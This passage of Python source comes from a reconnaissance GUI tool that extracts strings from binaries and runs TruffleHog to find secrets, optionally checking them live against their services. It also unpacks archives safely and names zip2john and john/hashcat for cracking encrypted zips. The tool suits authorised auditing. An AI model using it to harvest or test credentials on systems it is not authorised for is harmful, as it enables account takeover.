        """Run `strings` over one file, ASCII and/or UTF-16LE (how .NET and
        Windows store most text), merged by file offset so neighbouring strings
        (a key name and its value) stay together. None if strings won't run."""
        rows = []
        for e in {"both": (None, "l"), "ascii": (None,), "utf16": ("l",)}[enc]:
            if self.stop_requested:
                break
            cmd = ["strings", "-a", "-t", "x", "-n", str(minlen)] + \
                (["-e", e] if e else []) + ["--", path]
            try:
                self.current_proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                                     stderr=subprocess.DEVNULL)
            except OSError:
                return None
            data, _ = self.current_proc.communicate()
            for line in data.decode("utf-8", "replace").splitlines():
                off, _sep, s = line.lstrip(" ").partition(" ")
                try:
                    rows.append((int(off, 16), s))
                except ValueError:
                    continue
        rows.sort(key=lambda r: r[0])
        return [s for _off, s in rows]

    def _fa_write_strings(self, path, lines):
        sdir = os.path.join(self._fa_outdir(), "strings")
        os.makedirs(sdir, exist_ok=True)
        out = os.path.join(sdir, self._fa_name(path, ".strings.txt"))
        with open(out, "w", encoding="utf-8", errors="replace") as f:
            f.write("\n".join(lines) + ("\n" if lines else ""))
        return out

    def _fa_minlen(self):
        try:
            return min(64, max(3, int(self.fa_minlen.get())))
        except ValueError:
            return 6

    # ---- strings ---- #
    def start_fa_strings(self):
        files = self._fa_targets()
        if not files:
            messagebox.showwarning("Input", "Add some files first.")
            return
        custom, rx = None, self.fa_grep.get().strip()
        if rx:
            try:
                custom = re.compile(rx, re.I)
            except re.error as e:
                messagebox.showwarning("Regex", f"Bad regex: {e}")
                return
        opts = {"minlen": self._fa_minlen(), "custom": custom,
                "enc": self.FA_ENCODINGS.get(self.fa_enc.get(), "both"),
                "show_all": self.fa_show_all.get()}
        self._launch(self.run_fa_strings, self.outputs["fileanalysis"], (files, opts))

    def run_fa_strings(self, files, opts):
        w = self.outputs["fileanalysis"]
        if not self.require(w, "strings"):
            return
        self._fa_start_output("strings", files)
        report = self._fa_report_path("strings_interesting", ".txt")
        stamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        summary, total, cap = [f"## strings run {stamp}"], 0, self.FA_SHOW_PER_LABEL
        for i, path in enumerate(files, 1):
            if self.stop_requested:
                break
            name, kind = os.path.basename(path), self._fa_kind(path)
            self.update_status(f"strings: {name} ({i}/{len(files)})")
            block = [f"\n=== [{i}/{len(files)}] {name}  ({kind}) ==="]
            if kind == "archive":
                block.append("  Compressed archive: strings would only see compressed "
                             "bytes. Click 'Extract archives' first\n  (TruffleHog can "
                             "also scan inside it as-is).")
                self.append(w, "\n".join(block) + "\n")
                continue
            lines = self._strings_extract(path, opts["minlen"], opts["enc"])
            if lines is None:
                self.append(w, "[!] Could not run strings.\n")
                break
            out = self._fa_write_strings(path, lines)
            hits = analyze_strings("\n".join(lines), opts["custom"])
            total += len(hits)
            block.append(f"  {len(lines)} strings -> {out}")
            by = {}
            for label, hit in hits:
                by.setdefault(label, []).append(hit)
            if by:
                summary.append(f"# {path}")
            for label, items in by.items():
                block.append(f"\n  [{label}] {len(items)}")
                block.extend(f"    {h}" for h in items[:cap])
                if len(items) > cap:
                    block.append(f"    ... {len(items) - cap} more in {report}")
                summary.extend(f"[{label}] {h}" for h in items)
            if not by:
                block.append("  Nothing interesting matched.")
            if opts["show_all"] and lines:
                more = len(lines) > self.FA_SHOW_ALL_MAX
                block.append(f"\n  --- all strings"
                             f"{f' (first {self.FA_SHOW_ALL_MAX})' if more else ''} ---")
                block.extend(lines[:self.FA_SHOW_ALL_MAX])
            self.append(w, "\n".join(block) + "\n")
        if len(summary) > 1:
            with open(report, "w", encoding="utf-8", errors="replace") as f:
                f.write("\n".join(summary) + "\n")
        self.append(w, f"\n[+] strings done: {total} finding(s) across {len(files)} "
                       f"file(s)" + (f" -> {report}" if len(summary) > 1 else "") + "\n")
        self.update_status(f"strings done: {total} finding(s).")

    # ---- trufflehog ---- #
    def start_fa_trufflehog(self):
        files = self._fa_targets()
        if not files:
            messagebox.showwarning("Input", "Add some files first.")
            return
        if self.fa_only_verified.get() and not self.fa_verify.get():
            messagebox.showwarning("Options", "'Show only verified' needs live "
                                              "verification on, or nothing can match.")
            return
        opts = {"verify": self.fa_verify.get(), "deep": self.fa_deep.get(),
                "only_verified": self.fa_only_verified.get(), "minlen": self._fa_minlen()}
        self._launch(self.run_fa_trufflehog, self.outputs["fileanalysis"], (files, opts))

    def run_fa_trufflehog(self, files, opts):
        w = self.outputs["fileanalysis"]
        if not self.require(w, "trufflehog"):
            return
        self._fa_start_output("trufflehog", files)
        targets, via = list(files), {}   # via: strings dump -> original file
        bins = [p for p in files if self._fa_kind(p) in ("binary", "utf16-text")]
        if opts["deep"] and bins and self.require(w, "strings"):
            self.append(w, f"[*] trufflehog skips binaries (DLL/EXE/...), so extracting "
                           f"strings from {len(bins)} file(s) for it to scan too ...\n")
            for p in bins:
                if self.stop_requested:
                    return
                self.update_status(f"strings for trufflehog: {os.path.basename(p)}")
                lines = self._strings_extract(p, opts["minlen"], "both")
                if lines:
                    out = self._fa_write_strings(p, lines)
                    via[out] = p
                    targets.append(out)
        if self.stop_requested:
            return
        results = "verified" if opts["only_verified"] else "verified,unknown,unverified"
        cmd = ["trufflehog", "filesystem", *targets, "--json", "--no-update",
               "--results=" + results]
        if not opts["verify"]:
            cmd.append("--no-verification")
        self.append(w, f"\n$ trufflehog filesystem <{len(files)} file(s)"
                       f"{f' + {len(via)} strings dump(s)' if via else ''}> --json "
                       f"--results={results}{'' if opts['verify'] else ' --no-verification'}\n")
        self.update_status(f"trufflehog: scanning {len(targets)} file(s) ...")
        jsonl = self._fa_report_path("trufflehog_findings", ".jsonl")
        found = []
        with open(jsonl, "w") as jf:
            def on_line(line):
                s = line.strip()
                if not s:
                    return
                try:
                    d = json.loads(s)
                except ValueError:
                    self.append(w, line + "\n")
                    return
                if not isinstance(d, dict):
                    return
                if "DetectorName" in d:
                    jf.write(s + "\n")
                    found.append(d)
                    self.append(w, self._fa_th_format(d, via))
                elif d.get("msg") == "finished scanning":
                    self.append(w, f"\n[*] trufflehog scanned {d.get('chunks', '?')} "
                                   f"chunk(s), {d.get('bytes', '?')} bytes\n")
                elif str(d.get("level", "")).startswith("error"):
                    self.append(w, f"[!] trufflehog: {d.get('msg', '')} "
                                   f"{d.get('error', '')}\n")
            self.run_stream(cmd, w, on_line=on_line, echo=False)
        if not found:
            os.remove(jsonl)
        nver = sum(1 for d in found if d.get("Verified"))
        dets = {}
        for d in found:
            dets[d.get("DetectorName", "?")] = dets.get(d.get("DetectorName", "?"), 0) + 1
        self.append(w, f"\n[+] trufflehog done: {len(found)} finding(s), {nver} verified"
                       + (f"  ({', '.join(f'{k}: {v}' for k, v in sorted(dets.items()))})"
                          if dets else "")
                       + (f"\n    JSON -> {jsonl}" if found else "") + "\n")
        self.update_status(f"trufflehog done: {len(found)} finding(s), {nver} verified.")

    @staticmethod
    def _fa_th_format(d, via):
        fs = ((d.get("SourceMetadata") or {}).get("Data") or {}).get("Filesystem") or {}
        f, line = fs.get("file", "?"), fs.get("line")
        src = via.get(f)
        if src:
            where = f"{src}  (strings dump {os.path.basename(f)}" + \
                (f", line {line})" if line else ")")
        else:
            where = f + (f"  line {line}" if line else "")
        err = d.get("VerificationError")
        status = "VERIFIED" if d.get("Verified") else ("UNKNOWN" if err else "unverified")
        raw, raw2 = str(d.get("Raw") or ""), str(d.get("RawV2") or "")
        out = [f"\n[{status}] {d.get('DetectorName', '?')}  —  {where}",
               f"    secret : {raw[:200]}"]
        if raw2 and raw2 != raw:
            out.append(f"    full   : {raw2[:300]}")
        extra = d.get("ExtraData")
        if isinstance(extra, dict) and extra:
            out.append("    extra  : " + ", ".join(f"{k}={v}" for k, v in extra.items())[:300])
        if err:
            out.append(f"    verify : {str(err)[:200]}")
        return "\n".join(out) + "\n"

    # ---- archives ---- #
    def start_fa_extract(self):
        files = [p for p in self._fa_targets() if self._fa_kind(p) == "archive"]
        if not files:
            messagebox.showinfo("Extract", "No archives among the selected files.")
            return
        self._launch(self.run_fa_extract, self.outputs["fileanalysis"], (files,))

    def run_fa_extract(self, files):
        w = self.outputs["fileanalysis"]
        base = os.path.join(self._fa_outdir(), "extracted")
        for path in files:
            if self.stop_requested:
                break
            dest = os.path.join(base, self._fa_name(path, ""))
            os.makedirs(dest, exist_ok=True)
            self.append(w, f"\n[*] Extracting {os.path.basename(path)} -> {dest}\n")
            self.update_status(f"Extracting {os.path.basename(path)} ...")
            try:
                how = self._fa_unpack(path, dest, w)
            except Exception as e:
                self.append(w, f"  [!] {e}\n")
                continue
            got = [os.path.join(r, f) for r, _d, fs in os.walk(dest) for f in fs]
            self.append(w, f"  {how}: {len(got)} file(s), added to the list\n")
            if got:
                self.master.after(0, lambda g=got: self._fa_add_paths(g))
        self.update_status("Extraction done.")

    def _fa_check_size(self, n):
        if n > self.FA_EXTRACT_MAX:
            raise RuntimeError(f"unpacks to over {self._human_size(self.FA_EXTRACT_MAX)} "
                               "— extract it by hand if you really want it")

    def _fa_unpack(self, path, dest, w):
        if zipfile.is_zipfile(path):
            with zipfile.ZipFile(path) as z:
                infos = z.infolist()
                self._fa_check_size(sum(i.file_size for i in infos))
                if any(i.flag_bits & 0x1 for i in infos):
                    raise RuntimeError("zip is password-protected — try zip2john + "
                                       "john/hashcat, then extract it by hand")
                z.extractall(dest)   # zipfile strips absolute paths and '..' parts
            return "zip"
        if tarfile.is_tarfile(path):
            skipped = []

            def safe(member, where):
                # data_filter blocks ../, absolute paths and links leading out of
                # dest. Site backups often hold such symlinks: skip just those.
                try:
                    return tarfile.data_filter(member, where)
                except tarfile.FilterError:
                    skipped.append(member.name)
                    return None
            with tarfile.open(path) as t:
                self._fa_check_size(sum(m.size for m in t.getmembers()))
                t.extractall(dest, filter=safe)
            if skipped:
                return (f"tar (skipped {len(skipped)} unsafe member(s): "
                        f"{', '.join(skipped[:5])}{' ...' if len(skipped) > 5 else ''})")
            return "tar"
        with open(path, "rb") as f:
            head = f.read(6)
        for magic, opener, kind in ((b"\x1f\x8b", gzip.open, "gzip"),
                                    (b"BZh", bz2.open, "bzip2"),
                                    (b"\xfd7zXZ", lzma.open, "xz")):
            if head.startswith(magic):
                base = os.path.basename(path)
                stem = re.sub(r'\.(gz|bz2|xz)$', '', base, flags=re.I)
                out = os.path.join(dest, sanitize_for_path(
                    stem if stem != base else base + ".out"))
                copied = 0
                with opener(path, "rb") as src, open(out, "wb") as dst:
                    while chunk := src.read(1 << 20):
                        copied += len(chunk)
                        self._fa_check_size(copied)
                        dst.write(chunk)
                return kind
        if self.has_tool("7z"):
            # dummy -p: an encrypted archive fails instead of prompting on the tty
            self.run_stream(["7z", "x", "-y", "-pghostrecon", f"-o{dest}", "--", path], w)
            return "7z"
        raise RuntimeError("format needs 7z (sudo apt-get install -y 7zip)")

if __name__ == "__main__":
    root = tk.Tk()
    app = GhostReconGUI(root)
    root.mainloop()
